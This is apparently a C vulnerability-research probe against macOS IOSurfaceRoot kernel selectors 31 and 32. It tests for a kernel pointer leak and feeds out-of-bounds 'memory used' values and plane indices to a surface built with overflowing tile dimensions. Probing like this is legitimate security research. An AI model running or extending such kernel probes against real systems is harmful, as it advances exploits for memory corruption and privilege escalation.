/*
 * IOSurface Selector 31/32 Probe
 * ===============================
 * Tests two sandbox-reachable selectors:
 *
 * Sel 31: s_set_cmp_tile_data_used_of_plane
 *   - Sets the "memory used" value for compressed tile data
 *   - Static RE shows NO bounds check on the value
 *   - Combined with our overflow surface, this could set "used" > allocSize
 *
 * Sel 32: s_get_graphics_comm_page_address
 *   - Returns a kernel address to userspace (potential info leak)
 *   - Static RE shows it calls a virtual method and returns raw result
 *
 * Build (macOS):
 *   clang -g -O1 -framework IOSurface -framework IOKit -framework CoreFoundation \
 *     -o iosurface_sel31_sel32_probe iosurface_sel31_sel32_probe.c
 *
 * Authorized security research on owned devices.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <mach/mach.h>
#include <IOSurface/IOSurface.h>
#include <IOKit/IOKitLib.h>

static const char *kr_str(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS: return "SUCCESS";
        case KERN_INVALID_ARGUMENT: return "INVALID_ARGUMENT";
        default: {
            static char buf[32];
            snprintf(buf, sizeof(buf), "0x%x", kr);
            return buf;
        }
    }
}

static void log_msg(FILE *f, const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    if (f) {
        va_start(ap, fmt);
        vfprintf(f, fmt, ap);
        va_end(ap);
        fflush(f);
    }
    fflush(stdout);
}

int main(int argc, char **argv) {
    const char *logpath = (argc > 1) ? argv[1] : "/tmp/sel31_32_probe.txt";
    FILE *logf = fopen(logpath, "w");

    log_msg(logf, "=== IOSurface Sel 31/32 Probe ===\n\n");

    /* Open IOSurfaceRoot connection */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        log_msg(logf, "FATAL: IOSurfaceRoot not found\n");
        return 1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        log_msg(logf, "FATAL: IOServiceOpen failed: %s\n", kr_str(kr));
        return 1;
    }
    log_msg(logf, "IOSurfaceRoot connection opened\n\n");

    /* ============================================================
     * TEST 1: Sel 32 — get_graphics_comm_page_address
     * ============================================================ */
    log_msg(logf, "[Test 1] Sel 32: get_graphics_comm_page_address\n");
    {
        uint64_t scalarOut[4] = {0};
        uint32_t scalarOutCnt = 1;

        kr = IOConnectCallMethod(conn, 32,
            NULL, 0, NULL, 0,
            scalarOut, &scalarOutCnt, NULL, NULL);

        log_msg(logf, "  Return: %s\n", kr_str(kr));
        if (kr == KERN_SUCCESS) {
            log_msg(logf, "  Address returned: 0x%llx\n", scalarOut[0]);
            if (scalarOut[0] > 0xffff000000000000ULL) {
                log_msg(logf, "  ** HIGH ADDRESS — potential kernel pointer leak! **\n");
            } else if (scalarOut[0] > 0x100000000ULL) {
                log_msg(logf, "  ** Above 4GB — could be a kernel virtual address **\n");
            } else {
                log_msg(logf, "  Low address — likely comm page or masked value\n");
            }
        }
    }

    log_msg(logf, "\n");

    /* ============================================================
     * TEST 2: Sel 31 — set_cmp_tile_data_used_of_plane
     * on a NORMAL surface first, then on overflow surface
     * ============================================================ */
    log_msg(logf, "[Test 2] Sel 31: set_cmp_tile_data_used_of_plane\n\n");

    /* Create a normal surface with compressed tiles */
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    int w = 64, h = 64, bpe = 4, pf = 0x42475241;
    CFNumberRef wv = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef hv = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef bv = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef pv = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"), wv);
    CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"), hv);
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"), bv);
    CFDictionarySetValue(props, CFSTR("IOSurfacePixelFormat"), pv);

    /* Add compressed tile info */
    int tw = 64, th = 64, tbd = 4096, sc = 2;
    CFNumberRef twv = CFNumberCreate(NULL, kCFNumberIntType, &tw);
    CFNumberRef thv = CFNumberCreate(NULL, kCFNumberIntType, &th);
    CFNumberRef tbv = CFNumberCreate(NULL, kCFNumberIntType, &tbd);
    CFNumberRef scv = CFNumberCreate(NULL, kCFNumberIntType, &sc);

    CFDictionarySetValue(props, CFSTR("IOSurfaceCompressedTileWidth"), twv);
    CFDictionarySetValue(props, CFSTR("IOSurfaceCompressedTileHeight"), thv);
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneBytesPerTileData"), tbv);
    CFDictionarySetValue(props, CFSTR("IOSurfaceSliceCount"), scv);

    IOSurfaceRef normalSurf = IOSurfaceCreate(props);
    if (!normalSurf) {
        log_msg(logf, "  FAIL: Could not create normal compressed surface\n");
    } else {
        uint32_t normalId = IOSurfaceGetID(normalSurf);
        size_t normalAlloc = IOSurfaceGetAllocSize(normalSurf);
        log_msg(logf, "  Normal surface: ID=%u, allocSize=%zu\n", normalId, normalAlloc);

        /* Try setting memoryUsed for plane 0 */
        for (uint32_t testVal = 0; testVal < 3; testVal++) {
            uint32_t memUsed;
            switch (testVal) {
                case 0: memUsed = 1024; break;       /* small, within alloc */
                case 1: memUsed = (uint32_t)normalAlloc; break; /* exact alloc */
                case 2: memUsed = 0xFFFFFFFF; break;  /* max uint32 */
            }

            uint64_t scalarIn[3] = { normalId, 0, memUsed };
            kr = IOConnectCallMethod(conn, 31,
                scalarIn, 3, NULL, 0,
                NULL, NULL, NULL, NULL);
            log_msg(logf, "  set_cmp_tile_used(id=%u, plane=0, used=%u): %s\n",
                    normalId, memUsed, kr_str(kr));
        }
        CFRelease(normalSurf);
    }

    log_msg(logf, "\n");

    /* ============================================================
     * TEST 3: Sel 31 on OVERFLOW surface
     * ============================================================ */
    log_msg(logf, "[Test 3] Sel 31 on overflow surface\n\n");

    /* Reconfigure for overflow: 65536 x 65537 tiles */
    int tw2 = 64, th2 = 64, tbd2 = 1, sc2 = 2;
    int tilesW = 65536, tilesH = 65537;
    CFNumberRef tw2v = CFNumberCreate(NULL, kCFNumberIntType, &tw2);
    CFNumberRef th2v = CFNumberCreate(NULL, kCFNumberIntType, &th2);
    CFNumberRef tbd2v = CFNumberCreate(NULL, kCFNumberIntType, &tbd2);
    CFNumberRef sc2v = CFNumberCreate(NULL, kCFNumberIntType, &sc2);
    CFNumberRef tilesWv = CFNumberCreate(NULL, kCFNumberIntType, &tilesW);
    CFNumberRef tilesHv = CFNumberCreate(NULL, kCFNumberIntType, &tilesH);

    CFMutableDictionaryRef oprops = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceWidth"), wv);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceHeight"), hv);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceBytesPerElement"), bv);
    CFDictionarySetValue(oprops, CFSTR("IOSurfacePixelFormat"), pv);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceCompressedTileWidth"), tw2v);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceCompressedTileHeight"), th2v);
    CFDictionarySetValue(oprops, CFSTR("IOSurfacePlaneBytesPerTileData"), tbd2v);
    CFDictionarySetValue(oprops, CFSTR("IOSurfaceSliceCount"), sc2v);
    CFDictionarySetValue(oprops, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesWv);
    CFDictionarySetValue(oprops, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesHv);

    IOSurfaceRef overflowSurf = IOSurfaceCreate(oprops);
    if (!overflowSurf) {
        log_msg(logf, "  FAIL: Could not create overflow surface\n");
    } else {
        uint32_t oId = IOSurfaceGetID(overflowSurf);
        size_t oAlloc = IOSurfaceGetAllocSize(overflowSurf);
        log_msg(logf, "  Overflow surface: ID=%u, allocSize=%zu\n", oId, oAlloc);
        log_msg(logf, "  Declared tile product: %llu bytes\n",
                (uint64_t)tilesW * tilesH * tbd2);

        /* Set memoryUsed to values beyond allocSize */
        uint32_t testVals[] = {
            (uint32_t)oAlloc,       /* exact alloc */
            (uint32_t)oAlloc * 2,   /* 2x alloc */
            0x01000000,             /* 16MB */
            0x10000000,             /* 256MB */
            0xFFFFFFFF,             /* max */
        };

        for (int i = 0; i < 5; i++) {
            uint64_t scalarIn[3] = { oId, 0, testVals[i] };
            kr = IOConnectCallMethod(conn, 31,
                scalarIn, 3, NULL, 0,
                NULL, NULL, NULL, NULL);
            log_msg(logf, "  set_cmp_tile_used(id=%u, plane=0, used=%u [%s alloc]): %s\n",
                    oId, testVals[i],
                    testVals[i] <= oAlloc ? "<=" : ">",
                    kr_str(kr));
        }

        /* Also try different plane indices */
        for (uint32_t plane = 0; plane < 5; plane++) {
            uint64_t scalarIn[3] = { oId, plane, 0xDEAD0000 + plane };
            kr = IOConnectCallMethod(conn, 31,
                scalarIn, 3, NULL, 0,
                NULL, NULL, NULL, NULL);
            log_msg(logf, "  set_cmp_tile_used(id=%u, plane=%u, used=0x%x): %s\n",
                    oId, plane, 0xDEAD0000 + plane, kr_str(kr));
        }

        CFRelease(overflowSurf);
    }

    CFRelease(oprops);
    CFRelease(props);
    CFRelease(wv); CFRelease(hv); CFRelease(bv); CFRelease(pv);

    log_msg(logf, "\n=== Probe complete ===\n");
    if (logf) fclose(logf);
    IOServiceClose(conn);
    return 0;
}
